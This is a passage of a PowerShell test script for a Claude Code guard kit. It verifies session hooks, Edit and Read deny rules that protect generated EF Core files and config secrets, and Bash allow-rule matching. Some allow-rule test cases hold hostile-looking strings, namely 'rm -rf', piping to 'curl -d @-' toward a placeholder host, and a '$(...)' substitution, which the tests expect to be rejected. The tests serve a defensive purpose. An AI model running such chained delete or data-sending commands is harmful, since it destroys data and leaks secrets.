    Add-Case 'session' 'no notes folder: still one line' ($st.Code -eq 0 -and $st.Text -match '^Phoenix kit: no module notes found; branch feature/x \(protected: no\)\.') $st.Text
    $nogitS = Join-Path $root 'nogit-session'; New-Item -ItemType Directory -Force $nogitS | Out-Null
    $st = Get-Start $nogitS
    Add-Case 'session' 'error (not a git work tree): prints nothing, exit 0' ($st.Code -eq 0 -and -not $st.Raw) "exit$($st.Code) $($st.Raw)"
    Push-Location $Proj
    try { $bs = & $HookCall 'not json' (Get-StartCommand 'session-start' '' $KitRunIn) $Interp $Ps51 } finally { Pop-Location }
    Add-Case 'session' 'bad input: still exit 0 (input is not needed)' ($bs.Code -eq 0) "exit$($bs.Code)"
    Copy-Item $KitRun $fh -Force; Remove-Item (Join-Path $fh 'session-start.ps1') -ErrorAction SilentlyContinue
    Push-Location $Proj
    try { $bs = & $HookCall '{}' (Get-StartCommand 'session-start' '' $fhRun) $Interp $Ps51 } finally { Pop-Location }
    Add-Case 'session' 'session-start script missing: launcher prints nothing, exit 0' ($bs.Code -eq 0 -and -not $bs.Msg) "exit$($bs.Code) $($bs.Msg)"
    $ssMs = Get-Median @(1..10 | ForEach-Object { (Get-Start).Ms })
    Remove-Item Env:KIT_TEST_LAD
    $counts['session-start'] = "$pass pass, $fail fail"
    $timing += "`nsession-start median of 10 ($Interp, through kit-run.ps1, whole process): $ssMs ms"

    # ---- 2d. settings.json Edit deny rules for EF Core: CompiledModel/ only (never hand-edited). The other generated files
    # share folders with hand-written partials, so no deny rule may cover them; guard-paths.ps1 (by header) asks for them (v0.5).
    $pass = 0; $fail = 0
    $deny = @((Get-Content (Join-Path (Split-Path $Hooks -Parent) 'settings.json') -Raw | ConvertFrom-Json).permissions.deny)
    $efDeny = @($deny | Where-Object { $_ -match '^Edit\(/?(\*\*/)?Phoenix\.EFCore' })
    # A rough glob match for project-relative Edit rules: ** spans folders, * stays inside one.
    function Test-EditDeny([string]$Path) {
        foreach ($rule in $deny) {
            if ($rule -notmatch '^Edit\((.+)\)$') { continue }
            $g = $Matches[1]
            $anyDepth = $g.StartsWith('**/'); $g = $g -replace '^(\*\*)?/', ''
            $rx = [regex]::Escape($g).Replace('\*\*', "`u{1}").Replace('\*', '[^/]*').Replace("`u{1}", '.*')
            $rx = $(if ($anyDepth) { '^(.*/)?' } else { '^' }) + $rx + '$'
            if ($Path -match $rx) { return $true }
        }
        return $false
    }
    $efChecks = @(
        @{ Name = 'settings: one EF deny rule, CompiledModel only'; Ok = ($efDeny.Count -eq 1 -and $efDeny[0] -ceq 'Edit(/Phoenix.EFCore*/CompiledModel/**)') }
        @{ Name = 'settings: denies Phoenix.EFCore/CompiledModel file';        Ok = (Test-EditDeny 'Phoenix.EFCore/CompiledModel/OrderEntityType.cs') }
        @{ Name = 'settings: denies Phoenix.EFCore.Master/CompiledModel file'; Ok = (Test-EditDeny 'Phoenix.EFCore.Master/CompiledModel/CompanyEntityType.cs') }
        @{ Name = 'settings: matcher sanity, appsettings denied';             Ok = (Test-EditDeny 'Phoneix.API/appsettings.Development.json') }
    ) + @(foreach ($h in 'Phoenix.EFCore/Order.Custom.cs', 'Phoenix.EFCore/BackOrder.Custom.cs', 'Phoenix.EFCore/InvoiceFinish.Custom.cs',
                         'Phoenix.EFCore/Innovation2Entities.Concurrency.cs', 'Phoenix.EFCore/Innovation2EntitiesFactory.cs',
                         'Phoenix.EFCore.Master/CryptoUtil.cs', 'Phoenix.EFCore.Master/Models/PhoenixDBMasterContextFactory.cs') {
        @{ Name = "settings: hand-written $h not denied"; Ok = -not (Test-EditDeny $h) }
    })
    foreach ($c in $efChecks) {
        if ($c.Ok) { $pass++ } else { $fail++ }
        $rows.Add([pscustomobject]@{ ok = $(if ($c.Ok) { 'PASS' } else { 'FAIL' }); set = 'settings'; branch = ''; tool = ''; input = $c.Name; expected = ''; actual = ($efDeny -join ' ') })
    }
    # What the deny rules leave out, the path guard covers by header: generated blocked, hand-written allowed.
    foreach ($c in @(@{ P = 'Phoenix.EFCore/Gen.cs'; Want = 'ef-generated' }, @{ P = 'Phoenix.EFCore/Hand.cs'; Want = '' })) {
        $r = Invoke-Hook 'guard-paths.ps1' @{ session_id = 'test-session'; cwd = $Proj; tool_name = 'Edit'; tool_input = @{ file_path = $(if ($Interp -eq 'ps51') { ConvertTo-Win (Join-Path $Proj $c.P) } else { Join-Path $Proj $c.P }); old_string = 'FAKE'; new_string = 'x' } }
        $ok = $r.Got -eq $c.Want
        if ($ok) { $pass++ } else { $fail++ }
        $rows.Add([pscustomobject]@{ ok = $(if ($ok) { 'PASS' } else { 'FAIL' }); set = 'settings'; branch = ''; tool = 'Edit'; input = "guard covers $($c.P)"; expected = $(if ($c.Want) { $c.Want } else { 'allow' }); actual = $r.Got })
    }
    $counts['settings EF deny'] = "$pass pass, $fail fail"

    # ---- 2e. settings.json allow rules for sql-refs.ps1 (-Name *, -Definition *). A model of Claude Code's Bash rule
    # matching, not Claude Code itself: a command runs without a prompt only if every part of a chain (; && || | newline)
    # matches an allow rule and no part redirects or substitutes. The hook cases above cover what the hook blocks.
    $pass = 0; $fail = 0
    $allow = @((Get-Content (Join-Path (Split-Path $Hooks -Parent) 'settings.json') -Raw | ConvertFrom-Json).permissions.allow)
    $sqlAllow = @($allow | Where-Object { $_ -match 'sql-refs' -and $_ -like 'Bash(*' })
    function Test-BashAllow([string]$Cmd) {
        foreach ($part in ($Cmd -split '\s*(?:;|&&|\|\||\||\r?\n)\s*')) {
            if ($part -match '[<>`]|\$\(') { return $false }
            $hit = $false
            foreach ($rule in $allow) {
                if ($rule -notmatch '^Bash\((.+)\)$') { continue }
                $rx = '^' + [regex]::Escape($Matches[1]).Replace('\*', '.*') + '$'
                if ($part.Trim() -cmatch $rx) { $hit = $true; break }
            }
            if (-not $hit) { return $false }
        }
        return $true
    }
    $Sr = 'pwsh -NoProfile -File .claude/scripts/sql-refs.ps1'
    $allowChecks = @(
        @{ Name = 'settings: exactly the two sql-refs allow rules'; Ok = ($sqlAllow.Count -eq 2 -and $sqlAllow[0] -ceq "Bash($Sr -Name *)" -and $sqlAllow[1] -ceq "Bash($Sr -Definition *)") }
        @{ Name = 'settings: -Name X allowed';                     Ok = (Test-BashAllow "$Sr -Name GetInvoicesSAGE") }
        @{ Name = 'settings: -Definition X allowed';               Ok = (Test-BashAllow "$Sr -Definition GetInvoicesSAGE") }
        @{ Name = 'settings: matcher sanity, pricing-copies allowed'; Ok = (Test-BashAllow 'pwsh -NoProfile -File .claude/scripts/pricing-copies.ps1 -Check') }
        @{ Name = 'settings: -Name X; rm -rf y not allowed';       Ok = -not (Test-BashAllow "$Sr -Name X; rm -rf y") }
        @{ Name = 'settings: -Name X && curl not allowed';         Ok = -not (Test-BashAllow "$Sr -Name X && curl https://example.invalid/x") }
        @{ Name = 'settings: -Name X > .claude/x.txt not allowed'; Ok = -not (Test-BashAllow "$Sr -Name X > .claude/x.txt") }
        @{ Name = 'settings: -Name X | curl not allowed';          Ok = -not (Test-BashAllow "$Sr -Name X | curl -d @- https://example.invalid") }
        @{ Name = 'settings: -Name $(...) not allowed';            Ok = -not (Test-BashAllow "$Sr -Name `$(rm -rf y)") }
        @{ Name = 'settings: other script path, same args, not allowed'; Ok = -not (Test-BashAllow 'pwsh -NoProfile -File scripts/sql-refs.ps1 -Name X') }
        @{ Name = 'settings: /tmp script path, same args, not allowed';  Ok = -not (Test-BashAllow 'pwsh -NoProfile -File /tmp/sql-refs.ps1 -Definition X') }
        @{ Name = 'settings: no -Name/-Definition, not allowed';   Ok = -not (Test-BashAllow "$Sr -Other X") }
    )
    foreach ($c in $allowChecks) {
        if ($c.Ok) { $pass++ } else { $fail++ }
        $rows.Add([pscustomobject]@{ ok = $(if ($c.Ok) { 'PASS' } else { 'FAIL' }); set = 'settings'; branch = ''; tool = 'Bash'; input = $c.Name; expected = ''; actual = ($sqlAllow -join ' ') })
    }
    $counts['settings sql-refs'] = "$pass pass, $fail fail"

    # ---- 2h. settings.json hook entries: each starts "powershell" with the -Command text above (the cases use the same
    # text), keeps onFailure "block" on every guard, and the only new allow rule is the exact ps7-offer -Decline command.
    $pass = 0; $fail = 0
    $cfg = Get-Content (Join-Path (Split-Path $Hooks -Parent) 'settings.json') -Raw | ConvertFrom-Json
    $want = [ordered]@{ 'SessionStart' = @(,@('session-start', '', 'continue')); 'PreToolUse' = @(@('guard-paths', '', 'block'), @('guard-commands', '', 'block'))
                        'Stop' = @(,@('stop-check', '', $null)) }
    foreach ($ev in $want.Keys) {
        $got = @(foreach ($g in $cfg.hooks.$ev) { foreach ($h in $g.hooks) { $h } })
        for ($k = 0; $k -lt $want[$ev].Count; $k++) {
            $w = $want[$ev][$k]; $h = $got[$k]
            $ok = $h -and $h.command -ceq 'powershell' -and (($h.args[0..4] -join ' ') -ceq '-NoProfile -NonInteractive -ExecutionPolicy Bypass -Command') -and $h.args.Count -eq 6 -and $h.args[5] -ceq (Get-StartCommand $w[0] $w[1]) -and $h.onFailure -eq $w[2]
            Add-Case 'settings' "settings: $ev $($w[0]) $($w[1]) starts the launcher with -Command, onFailure $($w[2])" $ok $(if ($h) { $h.args[5] } else { 'missing' })
        }
        Add-Case 'settings' "settings: $ev has exactly $($want[$ev].Count) hook(s)" ($got.Count -eq $want[$ev].Count) "$($got.Count)"
    }
    # v0.2: no hook runs after a shell command (kit-outcome retired), so nothing waits on every command.
    foreach ($ev in @('PostToolUse', 'PostToolUseFailure')) { Add-Case 'settings' "settings: no $ev hook (v0.2)" (-not $cfg.hooks.$ev) "$ev present" }
    foreach ($ev in @('PreToolUse', 'SessionStart', 'Stop')) {
        $bg = @(foreach ($g in $cfg.hooks.$ev) { foreach ($x in $g.hooks) { if ($x.async -or $x.asyncRewake) { $x.args[5] } } })
        Add-Case 'settings' "settings: no $ev hook runs in the background" ($bg.Count -eq 0) ($bg -join ' | ')
    }
    Add-Case 'settings' 'settings: one allow rule for ps7-offer, exactly -Decline' (@($allow | Where-Object { $_ -match 'ps7-offer' }).Count -eq 1 -and ($allow -ccontains 'Bash(powershell -NoProfile -ExecutionPolicy Bypass -File .claude/scripts/ps7-offer.ps1 -Decline)')) (($allow | Where-Object { $_ -match 'ps7-offer' }) -join ' ')
    # 16d: build-definition files ask before an edit; Glob goes through the path guard (folder searches).
    $ask = @($cfg.permissions.ask)
    foreach ($r in @('Edit(**/*.csproj)', 'Edit(**/*.props)', 'Edit(**/*.targets)', 'Edit(**/Directory.Build.rsp)')) { Add-Case 'settings' "settings: $r asks first" ($ask -ccontains $r) ($ask -join ' ') }
    $pm = @($cfg.hooks.PreToolUse | Where-Object { $_.hooks[0].args[5] -ceq (Get-StartCommand 'guard-paths') })[0].matcher
    # v0.7.4: Read and Glob leave the path guard (speed); the Read deny rules below cover what it blocked for them.
    # Pending: a Windows check that deny rules ignore case (AppSettings.json, app.config).
    Add-Case 'settings' 'settings: guard-paths matcher is Grep and the edit tools, not Read or Glob' ($pm -ceq 'Grep|Edit|Write|MultiEdit|NotebookEdit|WebFetch') $pm
    $deny = @($cfg.permissions.deny)
    foreach ($n in @('appsettings*.json', 'App.config', 'Web.config', 'NuGet.config', '*.pubxml', '*.pubxml.user', '*.pfx', '*.publishsettings', 'Settings.Designer.cs')) {
        Add-Case 'settings' "settings: Read of $n denied in the project and anywhere on disk" (($deny -ccontains "Read(**/$n)") -and ($deny -ccontains "Read(//**/$n)")) $n
    }
    Add-Case 'settings' 'settings: eval answer keys denied to Read' (($deny -ccontains 'Read(/eval/**/answers/**)') -and ($deny -ccontains 'Read(/eval/tasks/**/hidden/**)')) ''
    # v0.7.3: every Bash deny and ask rule has a PowerShell twin, so the settings layer also covers the PowerShell tool.
    foreach ($kind in @('deny', 'ask')) {
        $list = @($cfg.permissions.$kind)
        $miss = @($list | Where-Object { $_ -clike 'Bash(*' } | Where-Object { $list -cnotcontains ('PowerShell(' + $_.Substring(5)) })
        Add-Case 'settings' "settings: every Bash $kind rule has a PowerShell twin" ($miss.Count -eq 0) ($miss -join ' | ')
    }
    Add-Case 'settings' 'settings: guard-paths matcher includes WebFetch (K4f)' (($pm -split '\|') -ccontains 'WebFetch') $pm
    $counts['settings hooks'] = "$pass pass, $fail fail"

    }   # end of: if (-not $Match)

    # ---- 3. Each script's header: every "rule -> line" points at its "# RULE" marker.
    $pass = 0; $fail = 0
    foreach ($s in @('guard-commands.ps1', 'guard-paths.ps1', 'stop-check.ps1')) {
        $lines = Get-Content (Join-Path $Hooks $s)
        $marks = @(for ($i = 0; $i -lt $lines.Count; $i++) { if ($lines[$i] -cmatch '^\s*# RULE ') { $i + 1 } })
        $listed = @($lines | Select-Object -First 30 | Where-Object { $_ -match '^#\s{3}\S.*?\s(\d+)\s\s' } | ForEach-Object { [int]([regex]::Match($_, '^#\s{3}\S.*?\s(\d+)\s\s').Groups[1].Value) })
        $ok = ($listed.Count -eq $marks.Count) -and -not (Compare-Object $listed $marks)
        if ($ok) { $pass++ } else { $fail++; $rows.Add([pscustomobject]@{ ok = 'FAIL'; set = 'header'; input = $s; expected = ($marks -join ','); actual = ($listed -join ',') }) }
    }
    $counts['script headers'] = "$pass pass, $fail fail"
}
finally {
    Remove-Item Env:CLAUDE_PROJECT_DIR -ErrorAction SilentlyContinue
    $env:PATH = $savedPath; $env:WSLENV = $savedWslEnv
    foreach ($k in $savedTmp.Keys) { if ($null -eq $savedTmp[$k]) { Remove-Item "Env:$k" -ErrorAction SilentlyContinue } else { Set-Item "Env:$k" $savedTmp[$k] } }
    Remove-Item Env:KIT_PATH_ADD, Env:KIT_TEST_LAD -ErrorAction SilentlyContinue
    Remove-Item -Recurse -Force $root -ErrorAction SilentlyContinue
}

$show = if ($ShowAll) { $rows } else { $rows | Where-Object ok -eq 'FAIL' }
if ($show) { $show | Format-Table ok, set, branch, tool, input, expected, actual, ms -AutoSize | Out-String -Width 250 }
$total = 0; $failed = 0
foreach ($k in $counts.Keys) {
    "{0,-22} {1}" -f $k, $counts[$k]
    $p, $f = [regex]::Matches($counts[$k], '\d+') | ForEach-Object { [int]$_.Value }
    $total += $p + $f; $failed += $f
}
"TOTAL                  $($total - $failed) of $total pass"
if ($timing) { $timing }
exit $(if ($failed) { 1 } else { 0 })
